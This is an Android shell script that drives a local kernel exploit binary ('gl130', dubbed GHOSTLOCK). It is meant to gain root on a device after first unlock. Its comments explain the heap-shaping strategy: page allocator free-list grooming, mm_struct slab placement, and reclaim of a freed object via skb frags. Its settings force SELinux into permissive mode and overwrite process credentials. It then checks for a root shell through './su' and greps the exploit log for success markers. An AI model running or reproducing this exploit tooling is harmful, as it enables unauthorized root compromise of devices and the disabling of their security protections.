#!/system/bin/sh
# AFU shot with the D4 "seed" shape.
#
# GHOSTLOCK_PRESTEAL=2 allocates the ~1040-block order-2 burst and RELEASES it
# BEFORE the first mm_struct slab is allocated, instead of holding it through
# the spray (mode 1) or not taking it at all (mode 0).  The point is to make
# free_list[MIGRATE_UNMOVABLE][order 2] non-empty when the leak child's
# mm_struct slab is allocated, so that slab page comes from a pageblock whose
# migratetype is UNMOVABLE by construction -- which is what lets the later
# free->skb-frag-frag reclaim land on the list it actually pops.
#
# Everything else is the BFU-proven shape: FLUSH default (bit0 load-bearing),
# FORCE_W1 (a previous run may have left SELinux permissive), realcred for W2.
cd /data/local/tmp || exit 1
L=/data/local/tmp/afu_seed_$$.log
rm -f "$L" su glroot.sock glroot.info
CE=$(getprop sys.user.0.ce_available)
(GHOSTLOCK_CE="$CE" GHOSTLOCK_TASK_LEAK=1 GHOSTLOCK_MAX_ATTEMPTS=2 \
 GHOSTLOCK_W2_SECOND=realcred GHOSTLOCK_FORCE_W1=1 GHOSTLOCK_PRESTEAL=2 \
 GHOSTLOCK_CHILD_EXIT_SECS=45 nohup ./gl130 >>"$L" 2>&1 </dev/null &)
sleep 50
echo "L=$L"
echo "rootprocs=$(ps -A -o USER,NAME 2>/dev/null | grep -c '^root *gl')"
echo "rootprobe=[$(./su -c 'echo ROOT-OK' </dev/null 2>/dev/null | tail -1)]"
grep -aE 'state |seed|reclaim:|target slab|TARGET SLAB|prepare_kernel_page ok|mcast route (won|seq)|child is root|doors open|SELinux permissive' "$L" 2>/dev/null | tail -14
